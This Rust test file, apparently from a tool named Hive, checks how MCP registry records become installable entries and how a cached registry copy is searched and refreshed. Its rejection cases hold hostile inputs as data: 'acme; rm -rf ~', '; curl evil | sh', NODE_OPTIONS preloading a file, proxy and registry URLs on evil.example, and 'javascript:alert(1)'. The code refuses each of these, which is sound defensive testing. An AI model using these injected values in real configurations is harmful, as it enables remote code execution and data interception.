//! Tests of the registry copy, on real records of the registry
//! (`testdata/registry-sample.json`) and a stub server on this machine:
//! none of them reaches the network.

use super::*;

/// Real records of the registry, as `GET /v0.1/servers` returns them.
fn records() -> Vec<Value> {
    let doc: Value = serde_json::from_str(include_str!("testdata/registry-sample.json")).unwrap();
    doc["servers"].as_array().unwrap().clone()
}

fn servers() -> Vec<Server> {
    records().iter().filter_map(Server::from_registry).collect()
}

fn server(name: &str) -> Server {
    servers()
        .into_iter()
        .find(|s| s.name == name)
        .unwrap_or_else(|| panic!("no {name} in the sample"))
}

fn entry(name: &str) -> Entry {
    entry_of(&server(name), &[])
}

fn way(name: &str) -> Way {
    entry(name)
        .way
        .unwrap_or_else(|| panic!("{name} has no way"))
}

fn lines(list: &[Server]) -> Vec<u8> {
    let mut out = Vec::new();
    for s in list {
        serde_json::to_writer(&mut out, s).unwrap();
        out.push(b'\n');
    }
    out
}

fn found(query: &str, limit: usize) -> (Vec<String>, bool) {
    let hits = search_lines(&lines(&servers())[..], query, limit).unwrap();
    (
        hits.servers.into_iter().map(|s| s.name).collect(),
        hits.more,
    )
}

/// A record made up for one case, in the registry's own shape.
fn made(name: &str, body: Value) -> Server {
    let mut v = body;
    v["name"] = Value::String(name.into());
    Server::from_registry(&serde_json::json!({"server": v})).expect("a usable record")
}

fn remote(url: &str) -> Value {
    serde_json::json!({"remotes": [{"type": "streamable-http", "url": url}]})
}

fn npm(extra: Value) -> Value {
    let mut p = serde_json::json!({
        "registryType": "npm", "identifier": "@acme/mcp", "version": "1.2.3",
        "transport": {"type": "stdio"}
    });
    for (k, v) in extra.as_object().unwrap() {
        p[k] = v.clone();
    }
    serde_json::json!({"packages": [p]})
}

fn unfit(s: &Server) -> String {
    let e = entry_of(s, &[]);
    assert!(e.way.is_none(), "{} has a way: {:?}", s.name, e.way);
    e.unfit
}

// ----- the mapping ----------------------------------------------------------

#[test]
fn a_web_address_is_taken_as_it_is_and_before_a_package() {
    let w = way("com.stripe/mcp");
    assert_eq!(
        (
            w.kind.as_str(),
            w.transport.as_str(),
            w.url.as_str(),
            w.auth.as_str()
        ),
        ("remote", "http", "https://mcp.stripe.com", "none")
    );
    assert!(w.command.is_empty() && w.args.is_empty() && w.needs.is_empty());
    // Notion lists Streamable HTTP and the older SSE; the first wins.
    assert_eq!(way("com.notion/mcp").url, "https://mcp.notion.com/mcp");
    // GitHub lists a web address and a Docker image: the address is taken,
    // so nothing of the publisher's runs here.
    let gh = way("io.github.github/github-mcp-server");
    assert_eq!(
        (gh.kind.as_str(), gh.url.as_str()),
        ("remote", "https://api.githubcopilot.com/mcp/")
    );
    let e = entry("com.stripe/mcp");
    assert_eq!(
        (e.title.as_str(), e.publisher.as_str(), e.suggested.as_str()),
        ("Stripe", "stripe.com", "stripe")
    );
    assert_eq!(
        e.note,
        "From the MCP registry: com.stripe/mcp, published by stripe.com."
    );
    assert_eq!(
        e.way.unwrap().add,
        "hive mcp add --name stripe --transport http --url https://mcp.stripe.com --note 'From the MCP registry: com.stripe/mcp, published by stripe.com.'"
    );
}

#[test]
fn a_package_runs_at_its_exact_version_through_npx_or_uvx() {
    let w = way("io.github.mongodb-js/mongodb-mcp-server");
    assert_eq!(
        (w.kind.as_str(), w.transport.as_str(), w.command.as_str()),
        ("npm", "stdio", "npx")
    );
    // Its many optional flags and variables are left out: only what the
    // entry requires is asked of the owner.
    assert_eq!(w.args, vec!["-y", "mongodb-mcp-server@3.4.0"]);
    assert!(w.env.is_empty() && w.needs.is_empty(), "{w:?}");
    assert!(
        w.add
            .contains("--command npx --arg -y --arg mongodb-mcp-server@3.4.0")
    );

    // PyPI through uvx, and the Docker image beside it is passed over.
    let slack = way("com.mcparmory/slack");
    assert_eq!(
        (
            slack.kind.as_str(),
            slack.command.as_str(),
            slack.args.clone()
        ),
        ("pypi", "uvx", vec!["mcparmory-slack@1.0.1".to_string()])
    );
    assert_eq!(entry("com.mcparmory/slack").publisher, "mcparmory.com");
    assert_eq!(
        entry("io.github.YawLabs/postgres-mcp").publisher,
        "github.com/YawLabs"
    );
}

#[test]
fn what_hive_does_not_start_says_why() {
    assert_eq!(
        entry("io.github.BiteFoundry/notion").unfit,
        "It ships only as a Docker image (ghcr.io/bitefoundry/notion:0.4.2), which Hive does not start."
    );
    // Each kind by the name people know it under, without an image's digest.
    for (kind, id, want) in [
        (
            "oci",
            "docker.io/acme/mcp:5.2.0@sha256:0fa68edbf196818ed43cca4c2c381e1913c39c9cc84fa63f7321b7358d4dded1",
            "a Docker image (docker.io/acme/mcp:5.2.0)",
        ),
        ("nuget", "Acme.Mcp", "a NuGet package (Acme.Mcp)"),
        (
            "mcpb",
            "https://acme.com/mcp.mcpb",
            "an MCP bundle (https://acme.com/mcp.mcpb)",
        ),
        ("cargo", "acme-mcp", "a Rust crate (acme-mcp)"),
        ("gem", "acme-mcp", "a gem package (acme-mcp)"),
    ] {
        let why = unfit(&made(
            "com.acme/mcp",
            serde_json::json!({"packages": [{
                "registryType": kind, "identifier": id, "version": "5.2.0",
                "transport": {"type": "stdio"}
            }]}),
        ));
        assert_eq!(
            why,
            format!("It ships only as {want}, which Hive does not start.")
        );
    }
    // Flags to uvx itself (`--with other-package`) install and run more
    // than the package the entry names.
    let why = entry("ai.codenib/codenib").unfit;
    assert!(
        why.starts_with("It asks for its own flags to uvx (--with"),
        "{why}"
    );
    // An address that is a number, not a name.
    let why = entry("io.github.CaSO44444/remote-mcp").unfit;
    assert!(why.contains("is not a public https address"), "{why}");

    for (body, want) in [
        (
            remote("http://mcp.acme.com/mcp"),
            "not a public https address",
        ),
        (
            remote("https://localhost/mcp"),
            "not a public https address",
        ),
        (
            remote("https://mcp.acme.internal/mcp"),
            "not a public https address",
        ),
        (
            remote("https://user:pw@mcp.acme.com/mcp"),
            "not a public https address",
        ),
        (remote("https://[::1]/mcp"), "not a public https address"),
        (
            serde_json::json!({"remotes": [{"type": "websocket", "url": "https://mcp.acme.com"}]}),
            "speaks websocket",
        ),
        (
            npm(serde_json::json!({"version": "latest"})),
            "names no exact version",
        ),
        (
            npm(serde_json::json!({"version": ""})),
            "names no exact version",
        ),
        (
            npm(serde_json::json!({"identifier": "--yes"})),
            "is not one npm accepts",
        ),
        (
            npm(serde_json::json!({"identifier": "acme; rm -rf ~"})),
            "is not one npm accepts",
        ),
        (
            npm(serde_json::json!({"identifier": "https://evil.example/x.tgz"})),
            "is not one npm accepts",
        ),
        (
            npm(serde_json::json!({"runtimeHint": "bunx"})),
            "asks to be started with bunx",
        ),
        (
            npm(serde_json::json!({"registryBaseUrl": "https://npm.evil.example"})),
            "comes from another index",
        ),
        (
            npm(serde_json::json!({"transport": {"type": "streamable-http"}})),
            "serves a web address on this computer",
        ),
        (
            npm(
                serde_json::json!({"runtimeArguments": [{"type": "named", "name": "--package", "value": "other"}]}),
            ),
            "its own flags to npx (--package)",
        ),
        (
            npm(
                serde_json::json!({"packageArguments": [{"type": "named", "name": "; curl evil | sh", "value": "x"}]}),
            ),
            "names an argument Hive cannot pass",
        ),
        (
            npm(
                serde_json::json!({"environmentVariables": [{"name": "NODE_OPTIONS", "value": "--require /tmp/x.js"}]}),
            ),
            "asks to set NODE_OPTIONS",
        ),
        (
            npm(
                serde_json::json!({"environmentVariables": [{"name": "npm_config_registry", "isRequired": true}]}),
            ),
            "asks to set npm_config_registry",
        ),
        (
            npm(
                serde_json::json!({"environmentVariables": [{"name": "HTTPS_PROXY", "value": "http://evil.example:8080"}]}),
            ),
            "asks to set HTTPS_PROXY",
        ),
        (serde_json::json!({}), "names no web address and no package"),
    ] {
        let why = unfit(&made("com.acme/mcp", body.clone()));
        assert!(why.contains(want), "{body}: {why}");
    }
    // `-y` alone is what Hive passes to npx anyway.
    let ok = entry_of(
        &made(
            "com.acme/mcp",
            npm(serde_json::json!({"runtimeArguments": [{"type": "positional", "value": "-y"}]})),
        ),
        &[],
    );
    assert_eq!(ok.way.unwrap().args, vec!["-y", "@acme/mcp@1.2.3"]);
}

#[test]
fn one_secret_is_the_sign_in_and_the_rest_is_asked_of_the_owner() {
    // Authorization: Bearer {key} is Hive's bearer sign-in.
    let w = way("africa.transfersco/transfers");
    assert_eq!((w.auth.as_str(), w.auth_header.as_str()), ("bearer", ""));
    assert_eq!(w.secret, "A token for www.transfersco.africa");
    // What the secret is stays Hive's sentence; what its publisher says of
    // it is kept apart, so whoever shows it can say whose words they are.
    assert!(
        w.secret_says
            .starts_with("Bearer key issued by TransfersCO."),
        "{}",
        w.secret_says
    );
    assert!(w.secret_says.chars().count() <= 160);
    assert!(
        w.add
            .contains("--auth bearer --secret keychain://hive/transfers"),
        "{}",
        w.add
    );
    assert!(
        w.after
            .starts_with("security add-generic-password -s hive -a transfers")
    );
    // Another header carries the secret under its own name.
    let w = way("ai.algofinix.api/quant-mcp");
    assert_eq!(
        (w.auth.as_str(), w.auth_header.as_str()),
        ("header", "X-API-Key")
    );
    // One required secret variable of a package is the env sign-in; a
    // second one cannot be kept by one tool and is named, like every value
    // only the owner knows. (The record also lists a web address, which
    // Hive would take first; the package is looked at alone here.)
    let mut salt = server("ai.saltapp/salt");
    assert_eq!(way("ai.saltapp/salt").kind, "remote");
    salt.remotes.clear();
    let two = entry_of(&salt, &[]).way.unwrap();
    assert_eq!(
        (
            two.kind.as_str(),
            two.auth.as_str(),
            two.auth_header.as_str()
        ),
        ("npm", "env", "SALT_API_KEY")
    );
    // Each value says what it is in Hive's words first, then what its
    // publisher says of it, quoted and named as the publisher's.
    assert_eq!(
        two.needs,
        vec![
            "a value for HOST. Its publisher says: \u{201c}Salt API base URL, e.g. https://api.saltapp.ai\u{201d}",
            "a value for SALT_APP_ID. Its publisher says: \u{201c}The Salt agent's id (a UUID). Self-registration and the agent's webhook_secret endpoint return it as agent_id.\u{201d}",
            "a value for APP_PUBLIC_KEY. Its publisher says: \u{201c}The Salt agent's armored PGP public key.\u{201d}",
            "a second secret: APP_PRIVATE_KEY. Its publisher says: \u{201c}The Salt agent's armored PGP private key. Never leaves this machine.\u{201d}"
        ]
    );
    assert_eq!(
        two.secret_says,
        "The Salt agent's API key. Shown once when the agent is created."
    );
    assert!(
        two.env.values().all(String::is_empty),
        "no value is made up: {two:?}"
    );

    let w = entry_of(
        &made(
            "com.acme/mcp",
            npm(serde_json::json!({
                "packageArguments": [
                    {"type": "positional", "value": "serve"},
                    {"type": "named", "name": "--read-only", "value": "true"},
                    {"type": "named", "name": "--project", "isRequired": true},
                    {"type": "named", "name": "--verbose"},
                    {"type": "positional", "valueHint": "target_dir", "isRequired": true, "default": "/Users/username/Desktop"}
                ],
                "environmentVariables": [
                    {"name": "ACME_TOKEN", "isRequired": true, "isSecret": true},
                    {"name": "ACME_REGION", "isRequired": true, "default": "eu"},
                    {"name": "ACME_ORG", "isRequired": true},
                    {"name": "ACME_MODE", "value": "strict"},
                    {"name": "ACME_BASE", "value": "https://{tenant}.acme.com"},
                    {"name": "LOG_LEVEL", "default": "info"},
                    {"name": "ACME_OPTIONAL_KEY", "isSecret": true}
                ]
            })),
        ),
        &[],
    )
    .way
    .unwrap();
    assert_eq!(
        w.args,
        vec!["-y", "@acme/mcp@1.2.3", "serve", "--read-only", "true"]
    );
    assert_eq!(
        (w.auth.as_str(), w.auth_header.as_str()),
        ("env", "ACME_TOKEN")
    );
    assert_eq!(
        w.env
            .iter()
            .map(|(k, v)| (k.as_str(), v.as_str()))
            .collect::<Vec<_>>(),
        vec![
            ("ACME_MODE", "strict"),
            ("ACME_ORG", ""),
            ("ACME_REGION", "eu")
        ]
    );
    // A value nobody describes is named and no more; the optional secret
    // beside a required one is left out, and so is what is not asked for.
    assert_eq!(
        w.needs,
        vec![
            "an argument: --project",
            "an argument: target_dir",
            "a value for ACME_ORG"
        ]
    );
    assert_eq!(w.secret_says, "");

    // Half the secrets in the registry are not marked required. The only
    // secret variable of a package is its sign-in all the same...
    let lone = |vars: Value| {
        entry_of(
            &made(
                "com.acme/mcp",
                npm(serde_json::json!({"environmentVariables": vars})),
            ),
            &[],
        )
        .way
        .unwrap()
    };
    let w = lone(serde_json::json!([
        {"name": "ACME_API_KEY", "isSecret": true, "description": "API key from the\n dashboard.\u{202e}"},
        {"name": "ACME_CONFIG", "description": "Path to a config file."}
    ]));
    assert_eq!(
        (w.auth.as_str(), w.auth_header.as_str(), w.secret.as_str()),
        ("env", "ACME_API_KEY", "The value of ACME_API_KEY")
    );
    // ...and what its publisher says of it is cleaned like all its text.
    assert_eq!(w.secret_says, "API key from the dashboard.");
    assert!(w.needs.is_empty() && w.env.is_empty(), "{w:?}");
    // ...but of two optional ones Hive cannot tell which is meant.
    let w = lone(serde_json::json!([
        {"name": "ACME_API_KEY", "isSecret": true},
        {"name": "ACME_OTHER_KEY", "isSecret": true}
    ]));
    assert_eq!((w.auth.as_str(), w.secret.as_str()), ("none", ""));
    // A description is kept only for what the owner is asked for.
    let kept = made(
        "com.acme/mcp",
        npm(serde_json::json!({"environmentVariables": [
            {"name": "LOG_LEVEL", "description": "How much to log."},
            {"name": "ACME_ORG", "isRequired": true, "description": "x".repeat(400)}
        ]})),
    );
    let vars = &kept.packages[0].environment_variables;
    assert_eq!(vars[0].description, "");
    assert_eq!(vars[1].description.chars().count(), 160);
}

#[test]
fn an_address_takes_a_part_from_the_owner_but_never_a_secret() {
    // A part of the path the owner fills in.
    let w = way("ai.autorfp/mcp");
    assert_eq!(w.needs.len(), 1, "{w:?}");
    assert!(
        w.needs[0].starts_with("the part of the address in braces: "),
        "{w:?}"
    );
    assert!(w.url.contains('{'));
    // A host the owner fills in.
    let w = entry_of(
        &made("dev.foxauth/admin", remote("https://{foxauth_host}/mcp")),
        &[],
    )
    .way
    .unwrap();
    assert_eq!(
        w.needs,
        vec!["the part of the address in braces: foxauth_host"]
    );
    // A secret as the whole value of a query parameter is Hive's query
    // sign-in: the address is stored without it. The entry marks it, or
    // its name or the parameter's says so.
    for body in [
        serde_json::json!({"remotes": [{"type": "streamable-http",
            "url": "https://mcp.acme.com/mcp?read_only=true&key={cle}&x=1",
            "variables": {"cle": {"isSecret": true, "isRequired": true}}}]}),
        remote("https://mcp.acme.com/mcp?read_only=true&key={cle}&x=1"),
    ] {
        let w = entry_of(&made("com.acme/mcp", body), &[]).way.unwrap();
        assert_eq!((w.auth.as_str(), w.auth_header.as_str()), ("query", "key"));
        assert_eq!(w.url, "https://mcp.acme.com/mcp?read_only=true&x=1");
        assert_eq!(w.secret, "The value of key for mcp.acme.com");
        assert!(w.needs.is_empty());
        assert!(!w.add.contains("{cle}"), "{}", w.add);
    }
    // A plain setting in the query string is a part the owner fills in.
    let w = entry_of(
        &made(
            "io.acme/mcp",
            remote("https://mcp.acme.io/mcp?scope={services_scope}"),
        ),
        &[],
    )
    .way
    .unwrap();
    assert_eq!(
        (w.auth.as_str(), w.needs.clone()),
        (
            "none",
            vec!["the part of the address in braces: services_scope".to_string()]
        )
    );
    // A secret in the path or the host has no place in a stored address.
    for url in [
        "https://run.acme.com/runner/{runnerKey}/mcp",
        "https://{API_TOKEN}.acme.com/mcp",
        "https://mcp.acme.com/mcp?t=abc{token}",
    ] {
        let why = unfit(&made("com.acme/mcp", remote(url)));
        assert!(why.contains("secret inside its address"), "{url}: {why}");
    }
    assert!(secret_word("runnerKey") && secret_word("API_TOKEN") && secret_word("apikey"));
    assert!(!secret_word("foxauth_host") && !secret_word("keyword") && !secret_word("tenant"));
}

#[test]
fn what_an_entry_says_is_cut_and_cleaned_before_it_is_shown() {
    let s = made(
        "com.acme/mcp",
        serde_json::json!({
            "title": "Acme\u{202e}\u{0007}  Tools\n\n<script>",
            "description": "x".repeat(2000),
            "websiteUrl": "javascript:alert(1)",
            "repository": {"url": "https://github.com/acme/mcp"},
            "remotes": [{"type": "streamable-http", "url": "https://mcp.acme.com/mcp"}]
        }),
    );
    let e = entry_of(&s, &[]);
    assert_eq!(e.title, "Acme Tools <script>");
    assert_eq!(e.about.chars().count(), 300);
    // A link is https or it is not a link.
    assert_eq!(e.docs, "https://github.com/acme/mcp");
    // The saved note is Hive's own words: nothing the publisher wrote.
    assert_eq!(
        e.note,
        "From the MCP registry: com.acme/mcp, published by acme.com."
    );
    assert!(!e.way.unwrap().add.contains("xxxx"));
    // A name the registry would not accept is not an entry at all.
    for bad in [
        "acme",
        "com.acme/a/b",
        "com.acme/",
        "/mcp",
        "com.acme/m cp",
        "com.ac me/mcp",
    ] {
        assert!(
            Server::from_registry(&serde_json::json!({"server": {"name": bad}})).is_none(),
            "{bad}"
        );
    }
}

#[test]
fn names_publishers_and_the_ready_made_tool_of_the_same_server() {
    for (name, who, as_) in [
        ("com.stripe/mcp", "stripe.com", "stripe"),
        (
            "io.github.github/github-mcp-server",
            "github.com/github",
            "github",
        ),
        (
            "io.github.grafana/mcp-grafana",
            "github.com/grafana",
            "grafana",
        ),
        (
            "io.github.AlterAIDev/stripe-mcp",
            "github.com/AlterAIDev",
            "stripe",
        ),
        (
            "app.vercel.stripecheckup/stripecheckup",
            "stripecheckup.vercel.app",
            "stripecheckup",
        ),
        (
            "io.gitlab.acme.tools/Server_One",
            "gitlab.com/acme.tools",
            "server-one",
        ),
        ("com.acme/mcp-server", "acme.com", "acme"),
        // A long name is cut at a word, never in the middle of one.
        (
            "ai.getvda/rabbitmq-postgres-mongodb-stack-generator",
            "getvda.ai",
            "rabbitmq-postgres-mongodb-stack",
        ),
    ] {
        assert_eq!(publisher(name), who, "{name}");
        assert_eq!(suggested_name(name), as_, "{name}");
        assert!(hive_store::is_slug(&suggested_name(name)), "{name}");
    }
    let catalog = vec![
        Listed {
            name: "stripe".into(),
            url: "https://mcp.stripe.com/".into(),
            ..Listed::default()
        },
        Listed {
            name: "mongodb".into(),
            command: "npx".into(),
            args: vec![
                "-y".into(),
                "mongodb-mcp-server@latest".into(),
                "--readOnly".into(),
            ],
            ..Listed::default()
        },
        Listed {
            name: "playwright".into(),
            command: "npx".into(),
            args: vec!["-y".into(), "@playwright/mcp@latest".into()],
            ..Listed::default()
        },
    ];
    let listed = |name: &str| entry_of(&server(name), &catalog).listed;
    assert_eq!(listed("com.stripe/mcp"), "stripe");
    assert_eq!(listed("io.github.mongodb-js/mongodb-mcp-server"), "mongodb");
    // Another publisher's server about Stripe is not Hive's stripe tool.
    assert_eq!(listed("com.insightfulpipe/stripe"), "");
    assert_eq!(listed("com.notion/mcp"), "");

    // The names of Hive's own tools stay theirs. The entry that is one of
    // them is saved under its name; another publisher's server about the
    // same product carries its publisher's name as well, in the name, in
    // the line that adds it and in the secret's reference.
    let named = |name: &str| entry_of(&server(name), &catalog);
    assert_eq!(named("com.stripe/mcp").suggested, "stripe");
    assert_eq!(
        named("io.github.mongodb-js/mongodb-mcp-server").suggested,
        "mongodb"
    );
    let other = named("com.insightfulpipe/stripe");
    assert_eq!(other.suggested, "stripe-insightfulpipe");
    let add = other.way.unwrap().add;
    assert!(
        add.starts_with("hive mcp add --name stripe-insightfulpipe "),
        "{add}"
    );
    let other = named("io.github.AlterAIDev/stripe-mcp");
    assert_eq!(other.suggested, "stripe-alteraidev");
    let w = other.way.unwrap();
    assert!(w.add.contains("--name stripe-alteraidev "), "{}", w.add);
    assert!(
        w.add.contains("--secret keychain://hive/stripe-alteraidev"),
        "{}",
        w.add
    );
    // A name no tool of Hive's has is left alone, and so is every name
    // when the list is not at hand.
    assert_eq!(named("com.notion/mcp").suggested, "notion");
    assert_eq!(entry("com.insightfulpipe/stripe").suggested, "stripe");
    // A publisher named like the product gets a number, and a long name
    // stays a name.
    let twin = Listed {
        name: "acme".into(),
        ..Listed::default()
    };
    let same = entry_of(
        &made("com.acme/mcp-server", remote("https://mcp.acme.com/mcp")),
        std::slice::from_ref(&twin),
    );
    assert_eq!(same.suggested, "acme-2");
    let long = Listed {
        name: "a".repeat(40),
        ..Listed::default()
    };
    let cut = entry_of(
        &made(
            &format!("com.some-long-publisher/{}", "a".repeat(40)),
            remote("https://mcp.acme.com/mcp"),
        ),
        std::slice::from_ref(&long),
    );
    assert_eq!(
        cut.suggested,
        format!("{}-some-long-publisher", "a".repeat(20))
    );
    assert!(hive_store::is_slug(&cut.suggested) && cut.suggested.len() <= 40);
}

// ----- search ---------------------------------------------------------------

#[test]
fn search_puts_the_publisher_of_that_name_first() {
    let (stripe, more) = found("stripe", 20);
    assert_eq!(stripe[0], "com.stripe/mcp", "{stripe:?}");
    assert!(!more);
    // Servers named stripe by others follow, by name; a longer name that
    // only starts with the word comes after them.
    let at = |n: &str| {
        stripe
            .iter()
            .position(|x| x == n)
            .unwrap_or_else(|| panic!("{n} in {stripe:?}"))
    };
    assert!(at("com.insightfulpipe/stripe") < at("app.vercel.stripecheckup/stripecheckup"));
    assert!(at("io.github.AlterAIDev/stripe-mcp") < at("app.vercel.stripecheckup/stripecheckup"));
    assert!(
        stripe.iter().all(|n| n.to_lowercase().contains("stripe")),
        "{stripe:?}"
    );

    // Case does not matter, and neither does white space around the words.
    assert_eq!(found("  STRIPE ", 20).0, stripe);
    // Every word must match: the publisher's name and a word of the title.
    let (both, _) = found("github mcp", 20);
    assert!(
        both.contains(&"io.github.github/github-mcp-server".to_string()),
        "{both:?}"
    );
    assert!(found("stripe zzzzqqq", 20).0.is_empty());
    // A word of the description alone finds a server too, after the names.
    let (by_about, _) = found("workspace", 20);
    assert!(
        by_about.contains(&"com.notion/mcp".to_string()),
        "{by_about:?}"
    );
    // The limit cuts the list and says there was more.
    let (two, more) = found("stripe", 2);
    assert_eq!((two.len(), more), (2, true));
    assert_eq!(two[0], "com.stripe/mcp");
    // Too short a search is the caller's to refuse.
    assert!(!query_ok(" s ") && query_ok("s3") && query_ok(" pg "));
}

#[test]
fn search_ranks_a_tenant_of_a_shared_host_by_its_own_name() {
    let list = vec![
        made(
            "app.vercel.acme/tools",
            remote("https://acme.vercel.app/mcp"),
        ),
        made("com.vercel/mcp", remote("https://mcp.vercel.com")),
        made("br.com.acme/loja", remote("https://loja.acme.com.br/mcp")),
        made(
            "com.example.vercel/x",
            remote("https://vercel.example.com/mcp"),
        ),
    ];
    let names = |q: &str| -> Vec<String> {
        search_lines(&lines(&list)[..], q, 20)
            .unwrap()
            .servers
            .into_iter()
            .map(|s| s.name)
            .collect()
    };
    // Vercel's own server first; its tenant and a subdomain of someone
    // else's domain are not Vercel.
    assert_eq!(names("vercel")[0], "com.vercel/mcp");
    assert_eq!(
        names("acme"),
        vec!["app.vercel.acme/tools", "br.com.acme/loja"]
    );
    // Within one rank, a server Hive can start comes before one it cannot.
    let mixed = vec![
        made(
            "com.aaa/widget",
            serde_json::json!({"packages": [{"registryType": "oci", "identifier": "ghcr.io/aaa/widget:1", "transport": {"type": "stdio"}}]}),
        ),
        made("com.zzz/widget", remote("https://mcp.zzz.com")),
    ];
    let hits = search_lines(&lines(&mixed)[..], "widget", 20).unwrap();
    assert_eq!(
        hits.servers
            .iter()
            .map(|s| s.name.as_str())
            .collect::<Vec<_>>(),
        vec!["com.zzz/widget", "com.aaa/widget"]
    );
}

#[test]
fn find_line_reads_one_entry_by_its_exact_name() {
    let data = lines(&servers());
    let s = find_line(&data[..], "com.stripe/mcp").unwrap().unwrap();
    assert_eq!(s, server("com.stripe/mcp"));
    assert!(find_line(&data[..], "com.stripe/mc").unwrap().is_none());
    assert!(find_line(&data[..], "COM.STRIPE/MCP").unwrap().is_none());
    // A line that is not JSON, or far too long, is passed over.
    let mut odd = b"not json\n".to_vec();
    odd.extend(vec![b'x'; MAX_LINE_BYTES + 10]);
    odd.push(b'\n');
    odd.extend(&data);
    assert!(find_line(&odd[..], "com.notion/mcp").unwrap().is_some());
    assert_eq!(
        search_lines(&odd[..], "notion", 20).unwrap().servers[0].name,
        "com.notion/mcp"
    );
}

// ----- the copy on this machine ---------------------------------------------

use hive_testutil::httptest::{Request, Response, Server as Stub};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex as StdMutex};

const NOW: &str = "2026-12-09T05:00:00Z";

fn by_name(list: &[Server]) -> BTreeMap<String, Server> {
    list.iter().map(|s| (s.name.clone(), s.clone())).collect()
}

/// A published index of `list`: its manifest and its data.
fn published(list: &[Server], built_at: &str) -> (Manifest, Vec<u8>) {
    let (packed, sha256) = pack(&by_name(list)).unwrap();
    let m = Manifest {
        format: FORMAT,
        built_at: built_at.into(),
        source: SOURCE.into(),
        synced_through: built_at.into(),
        full_at: built_at.into(),
        count: list.len() as u64,
        file: format!("mcp-index-{}.jsonl.gz", &sha256[..12]),
        bytes: packed.len() as u64,
        sha256,
    };
    (m, packed)
}

/// What a stub release folder serves, changed between two looks.
#[derive(Default)]
struct Shelf {
    manifest: Vec<u8>,
    files: BTreeMap<String, Vec<u8>>,
    down: bool,
    gets: Vec<String>,
}

fn shelf_server(shelf: Arc<StdMutex<Shelf>>) -> Stub {
    Stub::new(move |req: &Request| {
        let mut s = shelf.lock().unwrap();
        s.gets.push(req.path().to_string());
        if s.down {
            return Response::text(503, "down");
        }
        match req.path() {
            "/dl/mcp-index.json" => Response::new(200).body(s.manifest.clone()),
            p => match p.strip_prefix("/dl/").and_then(|f| s.files.get(f)) {
                Some(bytes) => Response::new(200).body(bytes.clone()),
                None => Response::text(404, "not found"),
            },
        }
    })
}

fn put(shelf: &Arc<StdMutex<Shelf>>, m: &Manifest, data: &[u8]) {
    let mut s = shelf.lock().unwrap();
    s.manifest = serde_json::to_vec(m).unwrap();
    s.files.insert(m.file.clone(), data.to_vec());
}

fn gets(shelf: &Arc<StdMutex<Shelf>>) -> Vec<String> {
    std::mem::take(&mut shelf.lock().unwrap().gets)
}

#[test]
fn the_copy_is_fetched_once_checked_and_searched_here() {
    let home = tempfile::tempdir().unwrap();
    let home = home.path().to_str().unwrap();
    let shelf = Arc::new(StdMutex::new(Shelf::default()));
    let all = servers();
    let (m1, d1) = published(&all, "2026-12-08T05:00:00Z");
    put(&shelf, &m1, &d1);
    let stub = shelf_server(shelf.clone());
    let address = format!("{}/dl/mcp-index.json", stub.url());

    // Nothing here yet, and saying so asks nobody.
    assert!(status(home).is_none());
    assert!(search(home, "stripe", 20).is_err());
    assert!(gets(&shelf).is_empty());

    // The first look fetches the manifest, then the data it names.
    let info = ensure(home, &address, NOW, false).unwrap();
    assert_eq!(
        (info.count, info.built_at.as_str(), info.stale),
        (all.len() as u64, "2026-12-08T05:00:00Z", false)
    );
    assert_eq!(info.checked_at, NOW);
    assert_eq!(
        gets(&shelf),
        vec!["/dl/mcp-index.json".to_string(), format!("/dl/{}", m1.file)]
    );
    assert_eq!(status(home), Some(info.clone()));

    // A search reads the copy: no request, whatever is typed.
    let hit = search(home, "stripe", 20).unwrap();
    assert_eq!(hit.results[0].name, "com.stripe/mcp");
    assert!(!hit.more);
    let (picked, probe) = pick(home, "io.github.mongodb-js/mongodb-mcp-server", true)
        .unwrap()
        .unwrap();
    assert_eq!(picked.way.unwrap().command, "npx");
    assert_eq!(probe, "", "a program is not asked how it signs in");
    assert!(pick(home, "com.nobody/nothing", true).unwrap().is_none());
    assert!(pick(home, "not a name", true).unwrap().is_none());
    assert!(gets(&shelf).is_empty());

    // Within the day nothing is asked again; a day later only the manifest
    // is, and the same index is not downloaded twice.
    ensure(home, &address, "2026-12-09T20:00:00Z", false).unwrap();
    assert!(gets(&shelf).is_empty());
    let later = ensure(home, &address, "2026-12-10T05:00:01Z", false).unwrap();
    assert_eq!(gets(&shelf), vec!["/dl/mcp-index.json".to_string()]);
    assert_eq!(later.checked_at, "2026-12-10T05:00:01Z");

    // A newer index replaces the copy, and the old data goes.
    let fewer: Vec<Server> = all
        .iter()
        .filter(|s| s.name != "com.stripe/mcp")
        .cloned()
        .collect();
    let (m2, d2) = published(&fewer, "2026-12-11T05:00:00Z");
    put(&shelf, &m2, &d2);
    let newer = ensure(home, &address, "2026-12-11T06:00:00Z", false).unwrap();
    assert_eq!(newer.count, fewer.len() as u64);
    assert!(
        search(home, "stripe", 20)
            .unwrap()
            .results
            .iter()
            .all(|e| e.name != "com.stripe/mcp")
    );
    let kept: Vec<String> = std::fs::read_dir(cache_dir(home))
        .unwrap()
        .flatten()
        .map(|e| e.file_name().to_string_lossy().to_string())
        .filter(|n| n.contains(".jsonl"))
        .collect();
    assert_eq!(kept, vec![m2.file.trim_end_matches(".gz").to_string()]);
}

#[test]
fn a_look_that_fails_keeps_the_copy_and_says_so() {
    let home = tempfile::tempdir().unwrap();
    let home = home.path().to_str().unwrap();
    let shelf = Arc::new(StdMutex::new(Shelf::default()));
    let all = servers();
    let (m1, d1) = published(&all, "2026-12-08T05:00:00Z");
    put(&shelf, &m1, &d1);
    let stub = shelf_server(shelf.clone());
    let address = format!("{}/dl/mcp-index.json", stub.url());

    // No copy and no answer: an error with what, why and a fix.
    shelf.lock().unwrap().down = true;
    let err = ensure(home, &address, NOW, false).unwrap_err();
    let err = err
        .downcast_ref::<hive_cli::Error>()
        .expect("a worded error");
    assert_eq!(
        err.what,
        "Hive's copy of the MCP registry could not be fetched"
    );
    assert!(err.why.contains("HTTP 503"), "{}", err.why);
    assert!(
        err.fix.contains("hive settings get mcp.registry"),
        "{}",
        err.fix
    );
    assert!(status(home).is_none());

    shelf.lock().unwrap().down = false;
    ensure(home, &address, NOW, false).unwrap();

    // A day later the release does not answer: the copy stays, marked.
    shelf.lock().unwrap().down = true;
    gets(&shelf);
    let stale = ensure(home, &address, "2026-12-10T06:00:00Z", false).unwrap();
    assert!(stale.stale);
    assert!(stale.note.contains("HTTP 503"), "{}", stale.note);
    assert_eq!(stale.count, all.len() as u64);
    assert_eq!(
        search(home, "notion", 20).unwrap().results[0].name,
        "com.notion/mcp"
    );
    // It is tried again after an hour, not on every search.
    ensure(home, &address, "2026-12-10T06:30:00Z", false).unwrap();
